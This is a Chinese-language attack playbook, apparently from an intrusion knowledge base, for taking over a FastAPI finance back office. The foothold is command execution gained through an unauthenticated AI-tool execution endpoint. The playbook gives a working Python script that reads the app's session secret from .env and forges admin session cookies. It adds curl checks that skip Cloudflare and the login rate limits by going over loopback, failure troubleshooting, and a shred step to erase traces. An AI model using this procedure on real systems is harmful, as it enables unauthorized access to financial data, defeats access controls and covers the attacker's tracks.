# AC 财务系统（FastAPI + uvicorn）会话签名密钥本机明文可取 → 离线伪造 ac_session 直入后台

> 脱敏：真实域名/宿主/用户名在正文中以占位符表示（实例见 asset_target 元数据）；secret、cookie 原值不入库。

## 0. 适用面与前置条件

- 目标为自研财务/运营后台：FastAPI + uvicorn（`server: uvicorn`），浏览器 Cookie 名为 `ac_session`。
- **前提 A**：已在应用宿主上取得命令执行（本实例经该主机上一个零鉴权 CLI 执行通道的 `POST /api/claude/execute` 以 bash 落地），或至少拿到能读 `.env` 的任意文件读。
- **前提 B**：能读 `<应用目录>/.env`（实例中该文件属主即当前执行身份）。
- **前提 C**：登录侧有 Cloudflare + 登录限流（本实例 CF 侧 5 次/15 分钟锁定）——本文的打法正是为了**完全不碰登录接口**。

## 1. 定位监听进程与工作目录

```bash
ss -lntp | grep ':8501'
# LISTEN 0 2048 0.0.0.0:8501 0.0.0.0:* users:(("python3",pid=8240,fd=7))

readlink /proc/8240/cwd
# /home/<user>/<app>        ← 源码与 .env 都在这

tr '\0' ' ' < /proc/8240/cmdline; echo
# /home/<user>/<app>/venv/bin/python3 -m uvicorn app.main:app --host 0.0.0.0 --port 8501
```

判据：`cmdline` 里出现 `uvicorn app.main:app --host 0.0.0.0 --port <p>`，且 cwd 目录内有 `.env`、`app/`、`venv/`。
（PM2 部署时可再 `pm2 list` 对照进程名，如 `finance-web`。）

## 2. 读会话实现，确认算法（必做，别照抄）

```bash
sed -n '1,200p' <cwd>/app/auth.py
```

要确认的四个点（任一不符都会导致伪造失效）：

1. Cookie 名（本例 `ac_session`）；
2. payload 结构（本例 `user|exp`，exp 为 unix 秒）；
3. 编码（本例 `base64.urlsafe_b64encode(...).rstrip("=")`）；
4. 摘要形式（本例 `hmac.new(secret, b64payload, sha256).hexdigest()`，用 `.` 连接）。
   注意有的实现是对**原始明文**签名、或 digest 用 base64 而非 hex —— 以代码为准。

同时确认 `.env` 中的键名：`SESSION_SECRET`（本例 64 字符）、`AUTH_USERS`（逗号分隔的用户名清单，本例含 `yeung`）。

## 3. 在目标机内离线生成会话（不打印 secret）

```python
# 在目标机内执行：只解析 .env 并按 app/auth.py 的算法签 cookie
# 输出仅含 USER / SECRET_LEN / COOKIE_FP，secret 与 cookie 原值不回显
import base64, hashlib, hmac, time

ENV  = "/home/<user>/<app>/.env"           # 用 /proc/<pid>/cwd 定位
OUT  = "/tmp/ac_session.txt"               # 只写本机临时文件，用完删除

def read_env(p):
    d = {}
    for line in open(p, encoding="utf-8", errors="replace"):
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, v = line.split("=", 1)
        d[k.strip()] = v.strip().strip("'").strip('"')
    return d

env    = read_env(ENV)
secret = env["SESSION_SECRET"].encode()
users  = [u.strip() for u in env.get("AUTH_USERS", "").split(",") if u.strip()]
user   = users[0]                          # 或指定管理员用户名

exp     = int(time.time()) + 3600
payload = base64.urlsafe_b64encode(f"{user}|{exp}".encode()).rstrip(b"=")   # ← 以 app/auth.py 为准
sig     = hmac.new(secret, payload, hashlib.sha256).hexdigest()             # ← 以 app/auth.py 为准
cookie  = f"{payload.decode()}.{sig}"

print("USER=%s SECRET_LEN=%d COOKIE_FP=%s EXP=%d" % (
    user, len(secret), hashlib.sha256(cookie.encode()).hexdigest()[:16], exp))
open(OUT, "w").write(cookie)
```

实测输出样例（原值已脱敏）：

```
USER=yeung SECRET_LEN=64 COOKIE_FP=0395ec7a6fab49ec EXP=1762xxxxxx
```

## 4. 回环直连验证（决定性判据）

```bash
# 正控：带伪造 cookie
curl -sS -D - -o body.html \
  -H "Cookie: ac_session=$(cat /tmp/ac_session.txt)" \
  http://127.0.0.1:8501/summary | head -20
wc -c body.html

# 期望：
# HTTP/1.1 200 OK
# server: uvicorn
# content-length: 213925
# body 为后台财务汇总页（含 Chart.js 配置 / 汇总表格）

# 负控（必做）：不带 cookie
curl -sS -D - -o /dev/null http://127.0.0.1:8501/summary | head -6
# 期望：HTTP/1.1 303 See Other
#       location: http://127.0.0.1:8501/login?next=%2Fsummary
```

判据三件套：
1. 正控 `200` 且 body 是**后台业务页**（体积远大于登录页；本例 213925B vs 登录页约 1520B，40 倍以上差距）；
2. 负控 `303` 跳 `/login?next=`，证明该页不是匿名可读，是伪造会话在起作用；
3. 响应头 `server: uvicorn` 确认打的是应用而非前置反代默认桩。

## 5. 为什么这一跳价值高（绕过面）

- **纯无状态签名会话**：`base64url(user|exp) + "." + HMAC`，无服务端 session 存储、无 IP/UA 绑定 → 拿到 secret 即可在任意机器离线生成任意用户（含管理员）的会话，可重复使用到 exp 为止。
- **绕开 Cloudflare**：回环 `127.0.0.1:8501` 直连应用，不经过 CF 边缘，也就绕开了 CF 侧的登录限流（本实例 5 次/15 分钟锁定）与任何 CF 层的 Bot/速率策略。
- **绕开口令**：全程不需要知道任何账号口令，不受口令强度与锁定策略约束。
- **公网等价**：若公网域名仅做 CF 代理（未上 CF Access），同一 cookie 直接带到 `https://<finance-host>/summary` 亦可；否则以回环结果为准，再考虑从宿主侧做端口转发。

## 6. 失败时的常见原因（按命中率排序）

1. **签名串拼错**：对明文 `user|exp` 签名而非 base64url 段；或 hex digest 与 base64 digest 混用；或 exp 被参与/未参与签名 —— 回读 `app/auth.py` 的 `_sign` / `make_session` 函数逐字符对齐。
2. **exp 过期 / 时钟偏差**：exp 用秒还是毫秒；服务端与本机时钟差 > 容忍窗口即拒。
3. **用户名不在清单里**：`AUTH_USERS` 的大小写与空白敏感；有的实现还比对 uid/role 字段，需连同 payload 结构一起对。
4. **取错 .env**：venv 内、PM2 ecosystem 文件、`/etc/` 下可能各有副本；以 `/proc/<pid>/cwd` 指向的那份为准，并用 `/proc/<pid>/environ` 交叉核对实际生效值。
5. **打错入口**：直接打公网域可能落到 CF 边缘或另一实例；先在宿主内 `curl 127.0.0.1:<port>` 确认逻辑成立，再上公网。
6. **应用有 root_path / 前缀**：路径要带前缀（本例直接 `/summary`）；否则拿到 303 或 404 易误判为伪造失败。
7. **存在服务端吊销**：若实现里另有 token 版本号/黑名单表，签名正确也会 303 —— 需先 Read 代码确认无此层。

## 7. 收尾

```bash
shred -u /tmp/ac_session.txt 2>/dev/null || rm -f /tmp/ac_session.txt
```

不在日志/命令历史里留 secret 或 cookie 原值；本条目与证据只保留 `SECRET_LEN` 与 `COOKIE_FP`。